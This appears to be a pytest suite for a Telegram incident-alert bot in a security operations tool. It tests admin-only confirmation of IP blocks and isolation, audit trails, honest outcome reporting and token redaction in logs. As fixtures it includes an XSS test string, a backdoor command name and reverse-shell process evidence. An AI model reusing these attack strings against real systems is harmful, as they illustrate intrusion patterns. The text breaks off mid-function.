"""Telegram incident-alert bot tests. Fully offline: the Telegram API is an httpx.MockTransport, the DB is
in-memory sqlite (StaticPool so every session shares one DB), and no real token is ever used.

Covers the spec's checks: new incident -> message with 2 buttons; no duplicate on re-poll; cutoff skips
pre-existing incidents; Analyze reads the stored analysis; Block asks for confirmation, and the admin's Xác nhận IS
the approval (request_block + approve_block on the existing access_control path, audited as "Telegram (admin)");
a press from a non-admin chat is ignored; and the token never reaches a log.
"""
from __future__ import annotations

import asyncio
import json
import logging
from datetime import datetime, timedelta, timezone

import httpx
import pytest
from sqlalchemy import func, select
from sqlalchemy.ext.asyncio import async_sessionmaker, create_async_engine
from sqlalchemy.pool import StaticPool

import app.models  # noqa: F401  (registers every table, incl. the Q&A run/trace tables Agent C writes)
from app.models.base import Base
from app.models.agent import Agent
from app.models.incident import Incident
from app.models.ai_analysis import AIAnalysis
from app.models.command import Command
from app.models.ip_block import IpBlock, IpBlockEvent, IpUnblock
from app.models.telegram import TelegramRuntime, TelegramSentIncident
from app.schemas.enums import IncidentSeverity, IncidentStatus
from app.services.response import access_control as ac
from app.core.config import settings
from app.models.decision_trace import AIAnalysisRun
from app.services.telegram import alerts
from app.services.telegram import qa as tqa_mod
from app.services.telegram.bot import TelegramBot, _safe_err

ADMIN = "999001"
OTHER = "424242"
FAKE_TOKEN = "SEKRET123:AAH-never-log-me"


def _now():
    return datetime.now(timezone.utc)


@pytest.fixture(autouse=True)
def _no_background_outcome_watch(monkeypatch):
    """The 'wait for the agent, then report the real outcome' task is tested directly; never left running here."""
    monkeypatch.setattr(alerts, "BLOCK_OUTCOME_WAIT_SECONDS", 0)


class FakeTelegram:
    """MockTransport-backed stand-in for api.telegram.org. Records what the bot sent."""

    def __init__(self):
        self.sent = []       # sendMessage payloads
        self.answered = []    # answerCallbackQuery payloads
        self.updates = []     # drained once on the next getUpdates
        self.get_calls = 0
        self.raise_exc = False

    def _handler(self, request: httpx.Request) -> httpx.Response:
        path = request.url.path
        body = json.loads(request.content.decode() or "{}") if request.content else {}
        if path.endswith("/getUpdates"):
            self.get_calls += 1
            if self.raise_exc:
                # Message embeds the token-bearing URL, as a real httpx error would — must NOT be logged.
                raise httpx.ConnectError(f"connection failed for {request.url}", request=request)
            ups, self.updates = self.updates, []
            return httpx.Response(200, json={"ok": True, "result": ups})
        if path.endswith("/sendMessage"):
            self.sent.append(body)
            return httpx.Response(200, json={"ok": True, "result": {"message_id": 1000 + len(self.sent)}})
        if path.endswith("/answerCallbackQuery"):
            self.answered.append(body)
            return httpx.Response(200, json={"ok": True, "result": True})
        return httpx.Response(200, json={"ok": True, "result": True})

    def bot(self) -> TelegramBot:
        return TelegramBot(FAKE_TOKEN, transport=httpx.MockTransport(self._handler))


@pytest.fixture
async def sf():
    engine = create_async_engine("sqlite+aiosqlite://", connect_args={"check_same_thread": False},
                                 poolclass=StaticPool)
    async with engine.begin() as conn:
        await conn.run_sync(Base.metadata.create_all)
    factory = async_sessionmaker(engine, expire_on_commit=False)
    yield factory
    await engine.dispose()


async def _seed_agent(sf, agent_id="victim"):
    async with sf() as s:
        s.add(Agent(id=agent_id, hostname="victim", ip_address="192.168.0.135", mac_address="00:11:22:33:44:55"))
        await s.commit()


async def _seed_incident(sf, inc_id="inc_demo1", *, created_at=None, source_ip="192.168.0.128", agent_id="victim"):
    ev = {"behavior": {"source_ip": source_ip, "classification": "brute_force", "evidence_id": "e1"}} if source_ip else {}
    async with sf() as s:
        s.add(Incident(id=inc_id, title="Brute force SSH <script>", description="x",
                       severity=IncidentSeverity.HIGH, status=IncidentStatus.OPEN, agent_id=agent_id,
                       risk_score=72.0, detection_evidence=ev, created_at=created_at or _now()))
        await s.commit()


async def _set_runtime(sf, *, alert_since, offset=0):
    async with sf() as s:
        rt = await s.get(TelegramRuntime, 1)
        if rt is None:
            s.add(TelegramRuntime(id=1, update_offset=offset, alert_since=alert_since))
        else:
            rt.alert_since, rt.update_offset = alert_since, offset
        await s.commit()


def _callback(inc_id, chat_id, *, action="a", cq_id="cq1"):
    return {"id": cq_id, "from": {"id": int(chat_id)},
            "message": {"message_id": 7, "chat": {"id": int(chat_id)}}, "data": f"{action}:{inc_id}"}


# ── New-incident alerts ─────────────────────────────────────────────────────────────────────────

async def test_new_incident_sends_alert_with_two_buttons(sf):
    await _seed_agent(sf)
    await _set_runtime(sf, alert_since=_now() - timedelta(hours=1))
    await _seed_incident(sf, "inc_demo1")
    fake = FakeTelegram()

    n = await alerts.send_new_incident_alerts(sf, fake.bot(), ADMIN)

    assert n == 1 and len(fake.sent) == 1
    msg = fake.sent[0]
    assert msg["chat_id"] == ADMIN
    buttons = msg["reply_markup"]["inline_keyboard"][0]
    assert [b["callback_data"] for b in buttons] == ["a:inc_demo1", "b:inc_demo1"]
    assert "Sự cố mới" in msg["text"] and "192.168.0.128" in msg["text"]
    assert "<script>" not in msg["text"] and "&lt;script&gt;" in msg["text"]  # HTML-escaped
    async with sf() as s:
        assert await s.get(TelegramSentIncident, "inc_demo1") is not None


async def test_no_duplicate_on_second_poll(sf):
    await _seed_agent(sf)
    await _set_runtime(sf, alert_since=_now() - timedelta(hours=1))
    await _seed_incident(sf, "inc_demo1")
    fake = FakeTelegram()
    bot = fake.bot()

    await alerts.send_new_incident_alerts(sf, bot, ADMIN)
    await alerts.send_new_incident_alerts(sf, bot, ADMIN)

    assert len(fake.sent) == 1  # second poll must not re-send


async def test_cutoff_skips_preexisting_incidents(sf):
    await _seed_agent(sf)
    await _set_runtime(sf, alert_since=_now())  # cutoff = now
    await _seed_incident(sf, "inc_old", created_at=_now() - timedelta(hours=2))  # created before cutoff
    fake = FakeTelegram()

    n = await alerts.send_new_incident_alerts(sf, fake.bot(), ADMIN)

    assert n == 0 and fake.sent == []
    async with sf() as s:
        assert await s.get(TelegramSentIncident, "inc_old") is None


async def test_first_run_sets_cutoff_and_does_not_backfill(sf):
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_pre", created_at=_now() - timedelta(minutes=5))  # exists before bot ever ran
    fake = FakeTelegram()

    n = await alerts.send_new_incident_alerts(sf, fake.bot(), ADMIN)

    assert n == 0 and fake.sent == []  # no runtime row yet -> cutoff = now -> pre-existing incident skipped
    async with sf() as s:
        rt = await s.get(TelegramRuntime, 1)
        assert rt is not None and rt.alert_since is not None


# ── Buttons ─────────────────────────────────────────────────────────────────────────────────────

async def test_analyze_button_returns_stored_analysis(sf):
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_a")
    async with sf() as s:
        s.add(AIAnalysis(id="aia1", incident_id="inc_a", analysis_type="triage",
                         summary="Chuỗi brute force SSH rồi đăng nhập thành công.",
                         root_cause="Mật khẩu yếu", mitre_techniques=[{"id": "T1110", "name": "Brute Force"}],
                         confidence=0.82, model_name="sec-q5:latest"))
        await s.commit()
    fake = FakeTelegram()

    ok = await alerts.handle_callback(sf, fake.bot(), _callback("inc_a", ADMIN, action="a"), ADMIN)

    assert ok is True
    assert len(fake.answered) == 1 and fake.answered[0]["callback_query_id"] == "cq1"
    assert len(fake.sent) == 1
    text = fake.sent[0]["text"]
    assert "Phân tích AI" in text and "brute force" in text and "T1110" in text


def _online(monkeypatch):
    """Treat the agent as connected and make command dispatch a no-op (no real WebSocket in tests)."""
    monkeypatch.setattr(ac, "online", lambda agent_id: True)

    async def _noop(*a, **k):
        return None

    monkeypatch.setattr(ac.command_dispatcher, "push_command", _noop)


async def test_block_button_shows_confirmation_and_creates_no_block(sf):
    # Step 1 (🚫 Chặn IP): the admin is asked to confirm; NOTHING is blocked yet.
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_b", source_ip="192.168.0.128")
    fake = FakeTelegram()

    ok = await alerts.handle_callback(sf, fake.bot(), _callback("inc_b", ADMIN, action="b"), ADMIN)

    assert ok is True
    async with sf() as s:
        assert await s.scalar(select(func.count()).select_from(IpBlock)) == 0  # no block created at step 1
    assert len(fake.sent) == 1
    buttons = fake.sent[0]["reply_markup"]["inline_keyboard"][0]
    assert [b["callback_data"] for b in buttons] == ["bc:inc_b", "bx:inc_b"]
    assert any("Xác nhận" in b["text"] for b in buttons) and "192.168.0.128" in fake.sent[0]["text"]


async def test_block_confirm_dispatches_real_block_via_existing_path(sf, monkeypatch):
    # Step 2 (✅ Xác nhận): the admin's confirmation IS the approval -> request_block + approve_block -> dispatched.
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_b", source_ip="192.168.0.128")
    _online(monkeypatch)
    fake = FakeTelegram()

    ok = await alerts.handle_callback(sf, fake.bot(), _callback("inc_b", ADMIN, action="bc"), ADMIN)

    assert ok is True
    async with sf() as s:
        blocks = list((await s.scalars(select(IpBlock))).all())
    assert len(blocks) == 1
    b = blocks[0]
    assert b.target_ip == "192.168.0.128" and b.incident_id == "inc_b"
    assert b.status == "DISPATCHED"                         # real block sent, not just pending
    assert b.requested_by == "telegram:admin" and b.approved_by == "telegram:admin"
    assert any("Đã gửi lệnh chặn" in m["text"] for m in fake.sent)
    assert not any("PENDING" in m["text"] or "chờ phê duyệt" in m["text"].lower() for m in fake.sent)
    unblock_btn = fake.sent[-1]["reply_markup"]["inline_keyboard"][0][0]
    assert unblock_btn["callback_data"] == f"u:{b.id}"      # Gỡ chặn offered


async def test_block_cancel_creates_nothing(sf):
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_b", source_ip="192.168.0.128")
    fake = FakeTelegram()

    ok = await alerts.handle_callback(sf, fake.bot(), _callback("inc_b", ADMIN, action="bx"), ADMIN)

    assert ok is True
    async with sf() as s:
        assert await s.scalar(select(func.count()).select_from(IpBlock)) == 0
    assert any("hủy" in m["text"].lower() for m in fake.sent)


async def test_block_confirm_idempotent_no_second_block(sf, monkeypatch):
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_b", source_ip="192.168.0.128")
    _online(monkeypatch)
    fake = FakeTelegram()
    bot = fake.bot()

    await alerts.handle_callback(sf, bot, _callback("inc_b", ADMIN, action="bc", cq_id="c1"), ADMIN)
    await alerts.handle_callback(sf, bot, _callback("inc_b", ADMIN, action="bc", cq_id="c2"), ADMIN)

    async with sf() as s:
        count = await s.scalar(select(func.count()).select_from(IpBlock))
    assert count == 1  # request_block de-dups on Agent+IP; approve_block replay is a no-op


async def test_block_button_no_valid_ip_reports_and_creates_nothing(sf):
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_noip", source_ip=None)  # no attributed source IP
    fake = FakeTelegram()

    ok = await alerts.handle_callback(sf, fake.bot(), _callback("inc_noip", ADMIN, action="b"), ADMIN)

    assert ok is True
    async with sf() as s:
        count = await s.scalar(select(func.count()).select_from(IpBlock))
    assert count == 0
    assert fake.answered and fake.answered[0].get("show_alert") is True


async def test_callback_from_non_admin_is_ignored(sf):
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_b", source_ip="192.168.0.128")
    fake = FakeTelegram()

    ok = await alerts.handle_callback(sf, fake.bot(), _callback("inc_b", OTHER, action="b"), ADMIN)

    assert ok is False
    async with sf() as s:
        count = await s.scalar(select(func.count()).select_from(IpBlock))
    assert count == 0               # no block created
    assert fake.sent == [] and fake.answered == []  # nothing acted on


async def test_unblock_button_dispatches_unblock(sf, monkeypatch):
    # ♻️ Gỡ chặn: request_unblock + approve_unblock on an already-effective block. Allowed once state is BLOCKED.
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_b", source_ip="192.168.0.128")
    _online(monkeypatch)
    async with sf() as s:
        b = await ac.request_block(s, "victim", "192.168.0.128", "inc_b", "seed block for unblock test", "telegram:admin")
        b = await ac.approve_block(s, b.id, "telegram:admin")
        b.effective_state = "BLOCKED"   # simulate the Agent's confirm/verify so unblock is permitted
        await s.commit()
        block_id = b.id

    fake = FakeTelegram()
    ok = await alerts.handle_callback(sf, fake.bot(), _callback(block_id, ADMIN, action="u"), ADMIN)

    assert ok is True
    async with sf() as s:
        unblocks = list((await s.scalars(select(IpUnblock))).all())
    assert len(unblocks) == 1 and unblocks[0].status == "DISPATCHED"
    assert any("gỡ chặn" in m["text"].lower() for m in fake.sent)


# ── Incident Q&A over admin text messages (A2) ──────────────────────────────────────────────────

def _message(text, chat_id, *, msg_id=11):
    return {"message_id": msg_id, "chat": {"id": int(chat_id)}, "from": {"id": int(chat_id)}, "text": text}


async def test_admin_text_message_answered_from_latest_incident(sf, monkeypatch):
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_q", source_ip="172.16.212.3")
    async with sf() as s:
        s.add(TelegramSentIncident(incident_id="inc_q", sent_at=_now(), message_id=5))
        await s.commit()

    captured = {}

    async def fake_complete(messages, **kw):
        captured["messages"] = messages
        return "Đây là sự cố thật: chuỗi tiến trình bất thường."

    from app.services.telegram import qa as tqa
    monkeypatch.setattr(tqa, "complete", fake_complete)
    monkeypatch.setenv("AI_ANALYST_FORCE_LOCAL", "0")     # the chat-model path needs the explicit opt-out

    fake = FakeTelegram()
    fake.updates = [{"update_id": 7, "message": _message("sự cố này là gì, có thật không?", ADMIN)}]

    handled = await alerts.process_updates(sf, fake.bot(), ADMIN)

    assert handled == 1
    assert any("sự cố thật" in m["text"] for m in fake.sent)                 # answer sent to admin
    user_msg = [m for m in captured["messages"] if m["role"] == "user"][0]["content"]
    assert "inc_q" in user_msg and "CÂU HỎI" in user_msg                     # model saw the incident + question
    async with sf() as s:
        rt = await s.get(TelegramRuntime, 1)
    assert rt.update_offset == 8                                            # offset advanced


async def test_text_from_non_admin_is_ignored(sf, monkeypatch):
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_q")
    async with sf() as s:
        s.add(TelegramSentIncident(incident_id="inc_q", sent_at=_now(), message_id=5))
        await s.commit()

    called = {"n": 0}

    async def fake_complete(messages, **kw):
        called["n"] += 1
        return "x"

    from app.services.telegram import qa as tqa
    monkeypatch.setattr(tqa, "complete", fake_complete)

    fake = FakeTelegram()
    fake.updates = [{"update_id": 8, "message": _message("gì vậy", OTHER)}]

    handled = await alerts.process_updates(sf, fake.bot(), ADMIN)

    assert handled == 0 and fake.sent == [] and called["n"] == 0            # not answered, model not called
    async with sf() as s:
        rt = await s.get(TelegramRuntime, 1)
    assert rt.update_offset == 9                                            # offset still advances past it


async def test_text_qa_without_incident_returns_notice_and_skips_model(sf, monkeypatch):
    called = {"n": 0}

    async def fake_complete(messages, **kw):
        called["n"] += 1
        return "x"

    from app.services.telegram import qa as tqa
    monkeypatch.setattr(tqa, "complete", fake_complete)

    from app.services.telegram.qa import answer_incident_question
    out = await answer_incident_question(sf, "sự cố là gì")

    assert "chưa có sự cố" in out.lower() and called["n"] == 0               # no incident -> no model call


async def test_qa_model_unavailable_falls_back_to_grounded_summary(sf):
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_q", source_ip="172.16.212.3")
    async with sf() as s:
        s.add(TelegramSentIncident(incident_id="inc_q", sent_at=_now(), message_id=5))
        await s.commit()

    from app.services.telegram.qa import answer_incident_question
    from app.services.cve_agent.model import ModelUnavailable

    async def boom(messages, **kw):
        raise ModelUnavailable("no key")

    out = await answer_incident_question(sf, "hacker chạy lệnh gì", completer=boom)
    assert "inc_q" in out and "tóm tắt" in out.lower()                       # grounded fallback, not a crash


# ── Update polling / offset ─────────────────────────────────────────────────────────────────────

async def test_process_updates_advances_offset_and_handles_admin_callback(sf):
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_a")
    async with sf() as s:
        s.add(AIAnalysis(id="aia1", incident_id="inc_a", analysis_type="triage", summary="s", confidence=0.5))
        await s.commit()
    fake = FakeTelegram()
    upd = {"update_id": 42, "callback_query": _callback("inc_a", ADMIN, action="a")}
    fake.updates = [upd]

    handled = await alerts.process_updates(sf, fake.bot(), ADMIN)

    assert handled == 1
    async with sf() as s:
        rt = await s.get(TelegramRuntime, 1)
    assert rt.update_offset == 43  # acked past update_id 42


# ── Secret hygiene ───────────────────────────────────────────────────────────────────────────────

def test_safe_err_never_contains_token():
    req = httpx.Request("POST", f"https://api.telegram.org/bot{FAKE_TOKEN}/getUpdates")
    resp = httpx.Response(400, request=req)
    err = httpx.HTTPStatusError(f"400 for url {req.url}", request=req, response=resp)
    out = _safe_err(err)
    assert "SEKRET123" not in out and "AAH-never-log-me" not in out
    assert out == "HTTPStatusError (HTTP 400)"


def test_httpx_request_log_for_telegram_is_dropped(caplog):
    # httpx logs every request URL at INFO; the Telegram URL embeds the token. The guard must drop those lines
    # while leaving other httpx request logs (e.g. ollama) intact.
    from app.services.telegram.bot import _install_token_log_guard
    _install_token_log_guard()
    httpx_logger = logging.getLogger("httpx")
    with caplog.at_level(logging.INFO, logger="httpx"):
        httpx_logger.info('HTTP Request: POST https://api.telegram.org/bot%s/getUpdates "HTTP/1.1 200 OK"' % FAKE_TOKEN)
        httpx_logger.info('HTTP Request: GET http://ollama:11434/api/tags "HTTP/1.1 200 OK"')
    assert "SEKRET123" not in caplog.text and "api.telegram.org" not in caplog.text
    assert "ollama" in caplog.text  # unrelated httpx logging is preserved


async def test_token_not_logged_on_getupdates_failure(sf, caplog):
    fake = FakeTelegram()
    fake.raise_exc = True
    with caplog.at_level(logging.DEBUG, logger="larp.telegram"):
        updates = await fake.bot().get_updates(0)
    assert updates == []
    assert "SEKRET123" not in caplog.text and "AAH-never-log-me" not in caplog.text


# ── Formatting, Quick Q&A, Agent Commands & Slash Menu ──────────────────────────────────────────

def test_markdown_to_telegram_html_renders_cleanly_and_escapes_xss():
    from app.services.telegram.formatting import md_to_telegram_html

    raw = (
        "### Nhận định\n"
        "- **Sự cố thật:** phát hiện `python3 /tmp/backdoor.py` từ IP `172.16.212.3`.\n"
        "- *Cảnh báo:* payload chứa `<script>alert(1)</script>`.\n"
        "```bash\nwhoami && id\n```"
    )
    out = md_to_telegram_html(raw)
    assert "<b>Nhận định</b>" in out
    assert "• <b>Sự cố thật:</b>" in out
    assert "<code>python3 /tmp/backdoor.py</code>" in out
    assert "<code>172.16.212.3</code>" in out
    assert "<i>Cảnh báo:</i>" in out
    assert "<script>" not in out and "&lt;script&gt;alert(1)&lt;/script&gt;" in out
    assert "<pre><code>whoami &amp;&amp; id</code></pre>" in out
    assert "**" not in out


async def test_qa_markdown_answer_is_converted_to_telegram_html(sf, monkeypatch):
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_fmt", source_ip="172.16.212.3")
    async with sf() as s:
        s.add(TelegramSentIncident(incident_id="inc_fmt", sent_at=_now(), message_id=9))
        await s.commit()

    async def fake_complete(messages, **kw):
        return "- **Nhận định:** Tấn công thật.\n- **Chi tiết:** IP `172.16.212.3` chạy `id`."

    from app.services.telegram import qa as tqa
    monkeypatch.setattr(tqa, "complete", fake_complete)
    monkeypatch.setenv("AI_ANALYST_FORCE_LOCAL", "0")     # the chat-model path needs the explicit opt-out

    fake = FakeTelegram()
    ok = await alerts.handle_callback(sf, fake.bot(), _callback("inc_fmt", ADMIN, action="q2"), ADMIN)
    assert ok is True
    assert len(fake.sent) == 1
    msg = fake.sent[0]
    assert "<b>Nhận định:</b>" in msg["text"]
    assert "<code>172.16.212.3</code>" in msg["text"]
    assert "<blockquote>" in msg["text"]
    assert "**" not in msg["text"]
    assert msg["reply_markup"]["inline_keyboard"]  # follow-up buttons attached


async def test_alert_keyboard_includes_qa_and_agent_command_buttons(sf):
    await _seed_agent(sf)
    await _set_runtime(sf, alert_since=_now() - timedelta(hours=1))
    await _seed_incident(sf, "inc_btns")
    fake = FakeTelegram()

    await alerts.send_new_incident_alerts(sf, fake.bot(), ADMIN)
    kb = fake.sent[0]["reply_markup"]["inline_keyboard"]
    assert [b["callback_data"] for b in kb[0]] == ["a:inc_btns", "b:inc_btns"]
    assert [b["callback_data"] for b in kb[1]] == ["qm:inc_btns", "cm:inc_btns"]


async def test_agent_command_yara_scan_dispatches_real_command(sf):
    from app.models.command import Command

    await _seed_agent(sf)
    await _seed_incident(sf, "inc_yara")
    fake = FakeTelegram()

    ok = await alerts.handle_callback(sf, fake.bot(), _callback("inc_yara", ADMIN, action="yara"), ADMIN)
    assert ok is True
    async with sf() as s:
        cmds = list((await s.scalars(select(Command))).all())
    assert len(cmds) == 1 and cmds[0].action == "yara_scan" and cmds[0].agent_id == "victim"
    assert "Quét YARA" in fake.sent[0]["text"]


async def test_isolate_requires_confirmation_before_creating_action(sf):
    from app.models.response_action import ResponseAction

    await _seed_agent(sf)
    await _seed_incident(sf, "inc_iso", source_ip=None)
    fake = FakeTelegram()

    ok = await alerts.handle_callback(sf, fake.bot(), _callback("inc_iso", ADMIN, action="iso"), ADMIN)
    assert ok is True
    async with sf() as s:
        assert await s.scalar(select(func.count()).select_from(ResponseAction)) == 0
    buttons = fake.sent[0]["reply_markup"]["inline_keyboard"][0]
    assert [b["callback_data"] for b in buttons] == ["isoc:inc_iso", "isox:inc_iso"]

    ok2 = await alerts.handle_callback(sf, fake.bot(), _callback("inc_iso", ADMIN, action="isoc", cq_id="cq2"), ADMIN)
    assert ok2 is True
    async with sf() as s:
        acts = list((await s.scalars(select(ResponseAction))).all())
    assert len(acts) == 1 and acts[0].action_type == "isolate"
    assert fake.sent[-1]["reply_markup"]["inline_keyboard"][0][0]["callback_data"] == "uiso:victim"


async def test_slash_commands_work_for_admin_and_ignore_others(sf):
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_slash")
    fake = FakeTelegram()
    bot = fake.bot()

    assert await alerts.handle_message(sf, bot, _message("/menu", OTHER), ADMIN) is False
    assert fake.sent == []

    assert await alerts.handle_message(sf, bot, _message("/menu", ADMIN), ADMIN) is True
    assert "LARP SOC Bot" in fake.sent[-1]["text"]

    assert await alerts.handle_message(sf, bot, _message("/status", ADMIN), ADMIN) is True
    assert "Tổng quan trạng thái" in fake.sent[-1]["text"]

    assert await alerts.handle_message(sf, bot, _message("/incidents", ADMIN), ADMIN) is True
    assert "inc_slash" in fake.sent[-1]["text"]



# ── PHẦN 3: Xác nhận trên Telegram = phê duyệt, có dấu vết thống nhất với web ───────────────────────────────────

async def test_block_confirm_writes_the_audit_trail_with_telegram_as_approval_source(sf, monkeypatch):
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_b", source_ip="192.168.0.128")
    _online(monkeypatch)
    fake = FakeTelegram()

    await alerts.handle_callback(sf, fake.bot(), _callback("inc_b", ADMIN, action="bc"), ADMIN)

    async with sf() as s:
        block = (await s.scalars(select(IpBlock))).one()
        events = list((await s.scalars(select(IpBlockEvent).where(IpBlockEvent.block_id == block.id))).all())
        view = await ac.load_view(s, block)
    by_name = {e.event: e for e in events}
    assert {"requested", "approved", "dispatched", "telegram_confirmed"} <= set(by_name)
    assert by_name["requested"].actor == by_name["approved"].actor == "telegram:admin"
    assert by_name["telegram_confirmed"].detail["approval_source"] == "Telegram (admin)"
    # The same trail is what the web Block list / Actions History renders.
    assert view["approved_by_label"] == view["approval_source"] == "Telegram (admin)"
    assert view["requested_by_label"] == "Telegram (admin)" and view["channel"] == "telegram"
    assert any(h["event"] == "telegram_confirmed" and h["actor_label"] == "Telegram (admin)" for h in view["history"])
    assert view["can"]["approve"] is False          # nothing left waiting in the approval queue
    assert "Telegram (admin)" in fake.sent[-1]["text"]


async def test_block_is_never_created_before_confirm_even_after_repeated_presses(sf, monkeypatch):
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_b", source_ip="192.168.0.128")
    _online(monkeypatch)
    fake = FakeTelegram()
    bot = fake.bot()

    for i in range(3):
        await alerts.handle_callback(sf, bot, _callback("inc_b", ADMIN, action="b", cq_id=f"c{i}"), ADMIN)
    await alerts.handle_callback(sf, bot, _callback("inc_b", ADMIN, action="bx", cq_id="cx"), ADMIN)

    async with sf() as s:
        assert await s.scalar(select(func.count()).select_from(IpBlock)) == 0
        assert await s.scalar(select(func.count()).select_from(IpBlockEvent)) == 0


async def test_block_confirm_when_agent_offline_creates_nothing_and_says_why(sf, monkeypatch):
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_b", source_ip="192.168.0.128")
    monkeypatch.setattr(ac, "online", lambda agent_id: False)
    fake = FakeTelegram()

    await alerts.handle_callback(sf, fake.bot(), _callback("inc_b", ADMIN, action="bc"), ADMIN)

    async with sf() as s:
        assert await s.scalar(select(func.count()).select_from(IpBlock)) == 0   # no orphan PENDING_APPROVAL row
    assert "Chưa chặn được" in fake.sent[-1]["text"] and "offline" in fake.sent[-1]["text"]


async def test_second_confirm_reports_the_existing_block_instead_of_a_new_one(sf, monkeypatch):
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_b", source_ip="192.168.0.128")
    _online(monkeypatch)
    fake = FakeTelegram()
    bot = fake.bot()

    await alerts.handle_callback(sf, bot, _callback("inc_b", ADMIN, action="bc", cq_id="c1"), ADMIN)
    await alerts.handle_callback(sf, bot, _callback("inc_b", ADMIN, action="bc", cq_id="c2"), ADMIN)

    async with sf() as s:
        assert await s.scalar(select(func.count()).select_from(IpBlock)) == 1
        confirmed = await s.scalar(select(func.count()).select_from(IpBlockEvent)
                                   .where(IpBlockEvent.event == "telegram_confirmed"))
    assert confirmed == 1                                   # audited once, not once per press
    assert "từ trước" in fake.sent[-1]["text"]


@pytest.mark.parametrize("status,effect,error,expected,phrase", [
    ("VERIFIED", "BLOCKED", None, "blocked", "Đã chặn xong"),
    ("FAILED", "NOT_BLOCKED", "nft: permission denied", "failed", "CHƯA chặn được"),
    ("DISPATCHED", "BLOCKING", None, "pending", "Chưa nhận được xác nhận"),
    # Lệnh từng VERIFIED nhưng tường lửa không còn luật (máy trạm khởi động lại): KHÔNG được báo "Đã chặn xong".
    ("VERIFIED", "NOT_BLOCKED", None, "pending", "Chưa thể coi là đã chặn"),
    ("VERIFIED", "UNKNOWN", None, "pending", "Chưa thể coi là đã chặn"),
])
async def test_outcome_message_reports_what_the_agent_really_did(sf, monkeypatch, status, effect, error, expected, phrase):
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_b", source_ip="192.168.0.128")
    _online(monkeypatch)
    fake = FakeTelegram()
    bot = fake.bot()
    await alerts.handle_callback(sf, bot, _callback("inc_b", ADMIN, action="bc"), ADMIN)
    async with sf() as s:
        block = (await s.scalars(select(IpBlock))).one()
        block.status, block.effective_state, block.error = status, effect, error
        await s.commit()
        block_id = block.id

    outcome = await alerts._report_block_outcome(sf, bot, ADMIN, block_id, "192.168.0.128",
                                                 wait_seconds=0, poll_seconds=0)

    assert outcome == expected and phrase in fake.sent[-1]["text"]
    if error:
        assert "permission denied" in fake.sent[-1]["text"]


async def test_confirm_on_a_recorded_block_asks_the_agent_again_instead_of_answering_from_the_record(sf, monkeypatch):
    """Lỗi 26/12: máy trạm khởi động lại nên mất luật, bản ghi vẫn "đang chặn", bot trả lời "Đang chặn ... từ trước"
    mà không gửi lệnh nào. Nay: Xác nhận lần nữa phải gửi lại đúng lệnh đó để máy trạm đọc tường lửa thật."""
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_b", source_ip="192.168.0.128")
    _online(monkeypatch)
    fake = FakeTelegram()
    bot = fake.bot()
    await alerts.handle_callback(sf, bot, _callback("inc_b", ADMIN, action="bc"), ADMIN)
    async with sf() as s:                                   # biên nhận đầu tiên: đã chặn và xác minh
        block = (await s.scalars(select(IpBlock))).one()
        block.status, block.effective_state = "VERIFIED", "BLOCKED"
        await s.commit()
        block_id = block.id

    await alerts.handle_callback(sf, bot, _callback("inc_b", ADMIN, action="bc"), ADMIN)

    async with sf() as s:
        assert await s.scalar(select(func.count()).select_from(IpBlock)) == 1      # không tạo lệnh chặn mới
        block = await s.get(IpBlock, block_id)
        assert (block.status, block.effective_state) == ("DISPATCHED", "BLOCKING")  # chờ biên nhận mới
        cmds = (await s.scalars(select(Command).where(Command.action == "block_ip"))).all()
        assert len(cmds) == 2 and {c.payload["block_id"] for c in cmds} == {block_id}
        assert block.command_id in {c.id for c in cmds} and any(c.payload.get("reassert") for c in cmds)
    text = fake.sent[-1]["text"]
    assert "đọc lại tường lửa" in text and "Đang chặn" not in text and "Đã chặn xong" not in text


async def test_recheck_result_tells_the_rule_was_already_there_and_counts_open_sessions(sf, monkeypatch):
    await _seed_agent(sf)
    await _seed_incident(sf, "inc_b", source_ip="192.168.0.128")
    _online(monkeypatch)
    fake = FakeTelegram()
    bot = fake.bot()
    await alerts.handle_callback(sf, bot, _callback("inc_b", ADMIN, action="bc"), ADMIN)
    async with sf() as s:
        block = (await s.scalars(select(IpBlock))).one()
        block.status, block.effective_state = "VERIFIED", "BLOCKED"
        block.receipt = {"outcome": "already_applied", "sessions_after": [{"pid": 8018, "local": "10.0.0.5:44321",
                                                                           "remote_port": 4444}]}
        await s.commit()
        block_id = block.id
    outcome = await alerts._report_block_outcome(sf, bot, ADMIN, block_id, "192.168.0.128",
                                                 wait_seconds=0, poll_seconds=0)
    text = fake.sent[-1]["text"]
    assert outcome == "blocked" and "Đã chặn xong" in text
    assert "kiểm tra lại" in text and "Còn 1 kết nối cũ" in text


def test_actor_labels_are_readable():
    assert ac.actor_label("telegram:admin") == "Telegram (admin)"
    assert ac.actor_label("policy_engine") == "Chính sách tự động"
    assert ac.actor_label("admin") == "admin" and ac.actor_label(None) is None


# ── PHẦN 4: Telegram dùng Agent C (cục bộ) — cùng lõi hỏi–đáp với web ───────────────────────────────────────────

REVERSE_SHELL_EVIDENCE = {
    "process": {"pid": 2819, "parent_pid": 2818, "name": "sh", "exe_path": "/bin/dash"},
    "ancestry": [{"pid": 2818, "parent_pid": 2817, "name": "bash", "exe_path": "/bin/bash"},
                 {"pid": 2817, "parent_pid": 1695, "name": "sh", "exe_path": "/bin/dash"},
                 {"pid": 1695, "parent_pid": 1, "name": "ircd", "exe_path": "/opt/unrealircd/src/ircd"}],
    "network": {"dst_ip": "172.16.212.3", "dst_port": 4444, "protocol": "tcp"},
}


async def _seed_reverse_shell(sf, inc_id="inc_rev"):
    await _seed_agent(sf)
